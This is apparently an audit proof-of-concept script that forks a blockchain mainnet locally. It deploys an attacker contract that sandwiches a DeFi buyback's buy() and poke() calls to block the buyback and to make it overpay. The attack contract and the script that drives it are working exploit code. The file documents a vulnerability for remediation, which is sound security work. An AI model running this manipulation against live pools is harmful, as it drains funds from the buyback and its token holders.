// Review 19 PoC: LatchBuybackV2's poked reference price (the review 18 L-1 fix) can be set in one transaction, and any
// caller can make a buy skip its swap in one transaction.
//   Part 1 (skip): after a fair poke, a contract buys LATCH (sqrt price down past the limit), calls buy(), and sells the
//     LATCH back. buy() takes the BuySkipped path: the lockers' half goes out, the swap half stays, and lastBuy is set,
//     so no buy can run for 15 minutes. Repeated every 15 minutes, no LATCH is ever bought.
//   Part 2 (reference): a contract buys LATCH, calls poke(), and sells the LATCH back in ONE transaction. The reference
//     is the pushed price; nothing needs to be held across a block boundary. In a later block the same sandwich around
//     buy() makes the buyback pay the pushed price (review 18's L-1, back again with one extra transaction).
// Runs on its own private fork of Elysium mainnet (port 18612, chain 31337) against the real Montra pool, its hook and
// the live LatchLocks, with a BuybackV2 it deploys there. It starts and stops the node; nothing is sent to mainnet.
//   cp audits/poc/19-buyback-ref.mjs /tmp/attack/poc/ && cd /tmp/attack && node poc/19-buyback-ref.mjs
import fs from "node:fs";
import { spawn } from "node:child_process";
import solc from "solc";
import { createPublicClient, createWalletClient, createTestClient, http, parseEther, formatEther, decodeEventLog } from "viem";
import { generatePrivateKey, privateKeyToAccount } from "viem/accounts";

const PORT = 18612, RPC = `http://127.0.0.1:${PORT}`;
const PM = "0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1", LATCH = "0x6940e31950470d61731a79bd0C9aA556b4Aa8EF4";
const FEE = 8388608, SPACING = 200, HOOK = "0x6b1216A40B65c83e9c9e18a562C446697B8cf8EC", LOCKS = "0x55322952f89652732DcE7E11cb6146e36Fcb376c";
const B = JSON.parse(fs.readFileSync("build/LatchBuybackV2.json", "utf8"));
const chain = { id: 31337, name: "fork", nativeCurrency: { name: "HYPE", symbol: "HYPE", decimals: 18 }, rpcUrls: { default: { http: [RPC] } } };
const pub = createPublicClient({ chain, transport: http(RPC, { timeout: 180_000 }) });
const tc = createTestClient({ chain, mode: "hardhat", transport: http(RPC, { timeout: 180_000 }) });
const node = spawn("npx", ["hardhat", "node", "--port", String(PORT), "--config", "hardhat.config.cjs"], { stdio: "ignore", env: { ...process.env, FORK_URL: "https://rpc.elysium.kinetiq.xyz" }, detached: true });
const stop = () => { try { process.kill(-node.pid); } catch {} };
process.on("exit", stop);
for (let i = 0; i < 240; i++) { try { await pub.getChainId(); break; } catch { await new Promise((r) => setTimeout(r, 1000)); } }
if ((await pub.getChainId()) !== 31337) throw new Error("not the private fork");

const src = `// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;
interface IPM {
    struct PoolKey { address c0; address c1; uint24 fee; int24 ts; address hooks; }
    struct SP { bool z; int256 a; uint160 l; }
    function unlock(bytes calldata) external returns (bytes memory);
    function swap(PoolKey memory, SP memory, bytes calldata) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(address) external;
    function take(address, address, uint256) external;
}
interface IBB { function buy() external; function poke() external; }
interface IT { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); }
contract Atk {
    uint160 constant MIN_SQRT = 4295128739;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970342;
    IPM immutable pm; address immutable latch; address immutable hooks; IBB immutable bb;
    constructor(address pm_, address latch_, address hooks_, address bb_) { pm = IPM(pm_); latch = latch_; hooks = hooks_; bb = IBB(bb_); }
    receive() external payable {}
    // swap x HYPE in, call the buyback (1 = buy, 2 = poke), swap all LATCH back, return the HYPE
    function run(uint256 x, uint8 what) external payable {
        if (x > 0) pm.unlock(abi.encode(uint8(1), x));
        if (what == 1) bb.buy(); else if (what == 2) bb.poke();
        uint256 l = IT(latch).balanceOf(address(this));
        if (l > 0) pm.unlock(abi.encode(uint8(2), l));
        (bool ok,) = msg.sender.call{value: address(this).balance}(""); require(ok);
    }
    function unlockCallback(bytes calldata d) external returns (bytes memory) {
        require(msg.sender == address(pm));
        (uint8 k, uint256 amt) = abi.decode(d, (uint8, uint256));
        IPM.PoolKey memory key = IPM.PoolKey(address(0), latch, ${FEE}, ${SPACING}, hooks);
        if (k == 1) {
            int256 delta = pm.swap(key, IPM.SP(true, -int256(amt), MIN_SQRT + 1), "");
            pm.settle{value: uint256(uint128(-int128(delta >> 128)))}();
            pm.take(latch, address(this), uint256(uint128(int128(delta))));
        } else {
            int256 delta = pm.swap(key, IPM.SP(false, -int256(amt), MAX_SQRT - 1), "");
            pm.sync(latch);
            require(IT(latch).transfer(address(pm), uint256(uint128(-int128(delta)))));
            pm.settle();
            pm.take(address(0), address(this), uint256(uint128(int128(delta >> 128))));
        }
        return "";
    }
}`;
const out = JSON.parse(solc.compile(JSON.stringify({ language: "Solidity", sources: { "A.sol": { content: src } }, settings: { optimizer: { enabled: true, runs: 200 }, outputSelection: { "*": { "*": ["abi", "evm.bytecode.object"] } } } })));
if ((out.errors || []).some((e) => e.severity === "error")) { console.error(out.errors); process.exit(2); }
const Atk = out.contracts["A.sol"].Atk;

const acct = () => privateKeyToAccount(generatePrivateKey());
const [me, keeper, attacker] = [acct(), acct(), acct()];
for (const a of [me, keeper, attacker]) await tc.setBalance({ address: a.address, value: parseEther("10000") });
const w = (a) => createWalletClient({ account: a, chain, transport: http(RPC, { timeout: 180_000 }) });
const wait = (hash) => pub.waitForTransactionReceipt({ hash });
const NOFEE = { maxFeePerGas: 0n, maxPriorityFeePerGas: 0n };
const bb = (await wait(await w(me).deployContract({ abi: B.abi, bytecode: B.bytecode, args: [PM, LATCH, FEE, SPACING, HOOK, LOCKS], ...NOFEE }))).contractAddress;
const atk = (await wait(await w(attacker).deployContract({ abi: Atk.abi, bytecode: "0x" + Atk.evm.bytecode.object, args: [PM, LATCH, HOOK, bb], ...NOFEE }))).contractAddress;
const R = (fn, args = []) => pub.readContract({ address: bb, abi: B.abi, functionName: fn, args });
const tick = async (s) => { await tc.increaseTime({ seconds: s }); await tc.mine({ blocks: 1 }); };
const evs = (r) => r.logs.filter((l) => l.address.toLowerCase() === bb.toLowerCase()).map((l) => { try { return decodeEventLog({ abi: B.abi, ...l }); } catch { return null; } }).filter(Boolean);
const call = async (a, fn) => { const r = await wait(await w(a).writeContract({ address: bb, abi: B.abi, functionName: fn, gas: 8_000_000n, ...NOFEE })); if (r.status !== "success") throw new Error(fn + " reverted"); await tc.mine({ blocks: 1 }); return r; };
const attack = async (x, what) => {
  const b0 = await pub.getBalance({ address: attacker.address });
  const r = await wait(await w(attacker).writeContract({ address: atk, abi: Atk.abi, functionName: "run", args: [x, what], value: x, gas: 12_000_000n, ...NOFEE }));
  if (r.status !== "success") throw new Error("attack tx reverted");
  await tc.mine({ blocks: 1 });
  return { r, cost: b0 - (await pub.getBalance({ address: attacker.address })) };
};
const isolated = async (fn) => { const id = await tc.snapshot(); try { return await fn(); } finally { await tc.revert({ id }); } };
const pct = (a, b) => (Number(((a - b) * 1_000_000n) / b) / 10_000).toFixed(2);
const show = (e) => e.map((x) => `${x.eventName}(${Object.entries(x.args).filter(([k]) => k !== "caller").map(([k, v]) => `${k}=${typeof v === "bigint" && v > 10n ** 12n && !/sqrt|limit/i.test(k) ? formatEther(v) : v}`).join(", ")})`).join("; ");

await wait(await w(me).sendTransaction({ to: bb, value: parseEther("10"), ...NOFEE }));
console.log(`BuybackV2 ${bb} (10 HYPE) on the private fork; Montra pool on ${PM}, hook ${HOOK}; attacker contract ${atk}`);

// baseline: a fair poke, then a plain buy in a later block
const base = await isolated(async () => {
  await call(keeper, "poke");
  const r = await call(keeper, "buy");
  return evs(r);
});
const bought = base.find((e) => e.eventName === "Bought");
console.log(`\nbaseline: poke, then buy() a block later: ${show(base)}`);
const fair = (bought.args.latchBought * 10n ** 18n) / bought.args.hypeSpent;
console.log(`  fair rate ${formatEther(fair)} LATCH per HYPE`);

console.log("\nPart 1: one transaction [buy LATCH with x HYPE, call buy(), sell the LATCH back] after a fair poke");
let skipX = 0n;
for (const x of ["0.05", "0.1", "0.2", "0.3", "0.5", "1"].map((s) => parseEther(s))) {
  const res = await isolated(async () => {
    await call(keeper, "poke");
    const lb0 = await R("lastBuy");
    const { r, cost } = await attack(x, 1);
    const e = evs(r);
    const tooSoon = await pub.simulateContract({ account: keeper, address: bb, abi: B.abi, functionName: "buy" }).then(() => "a second buy would run", (er) => { for (let z = er; z; z = z.cause) if (z.data?.errorName) return `a second buy now reverts ${z.data.errorName}`; return "a second buy now reverts"; });
    return { e, cost, lastBuyMoved: (await R("lastBuy")) !== lb0, tooSoon, latch: await R("totalLatchBought") };
  });
  const skipped = res.e.some((z) => z.eventName === "BuySkipped");
  console.log(`  x=${formatEther(x).padEnd(5)} HYPE: ${show(res.e)} · lastBuy set: ${res.lastBuyMoved} · ${res.tooSoon} · attacker cost ${formatEther(res.cost)} HYPE`);
  if (skipped && !skipX) skipX = x;
}

if (skipX) {
  console.log(`\n  repeated: every 15 minutes the attacker spends one such transaction (x=${formatEther(skipX)})`);
  await isolated(async () => {
    let spent = 0n;
    for (let i = 0; i < 6; i++) {
      await call(keeper, "poke");
      const { cost } = await attack(skipX, 1);
      spent += cost;
      await tick(15 * 60);
    }
    console.log(`  after 6 rounds: LATCH bought ${formatEther(await R("totalLatchBought"))}, HYPE to lockers ${formatEther(await R("totalHypeToLockers"))}, HYPE left ${formatEther(await pub.getBalance({ address: bb }))}, attacker spent ${formatEther(spent)} HYPE in all`);
  });
}

console.log("\nPart 2: one transaction [buy LATCH with x HYPE, call poke(), sell the LATCH back], then the sandwich around buy() a block later");
for (const x of ["1", "5", "20"].map((s) => parseEther(s))) {
  await isolated(async () => {
    const spot0 = await R("sqrtPrice");
    const p = await attack(x, 2);
    const ref = await R("refSqrt"), spot1 = await R("sqrtPrice");
    console.log(`  poke sandwich x=${formatEther(x)}: refSqrt ${ref} is ${pct(ref, spot1)}% from the pool's sqrt price ${spot1} after the same transaction (before it: ${spot0}); refReady next block: ${await R("refReady")}; cost ${formatEther(p.cost)} HYPE`);
    const s = await attack(x, 1);
    const b = s.e ?? evs(s.r);
    const bt = b.find((z) => z.eventName === "Bought");
    if (!bt) { console.log(`    buy sandwich: ${show(b)}`); return; }
    const rate = (bt.args.latchBought * 10n ** 18n) / bt.args.hypeSpent;
    console.log(`    buy sandwich x=${formatEther(x)}: buyback spent ${formatEther(bt.args.hypeSpent)} HYPE for ${formatEther(bt.args.latchBought)} LATCH = ${formatEther(rate)} LATCH/HYPE, ${pct(fair, rate)}% more HYPE per LATCH than the fair rate · attacker cost ${formatEther(s.cost)} HYPE (both transactions ${formatEther(s.cost + p.cost)})`);
  });
}
stop();
process.exit(0);
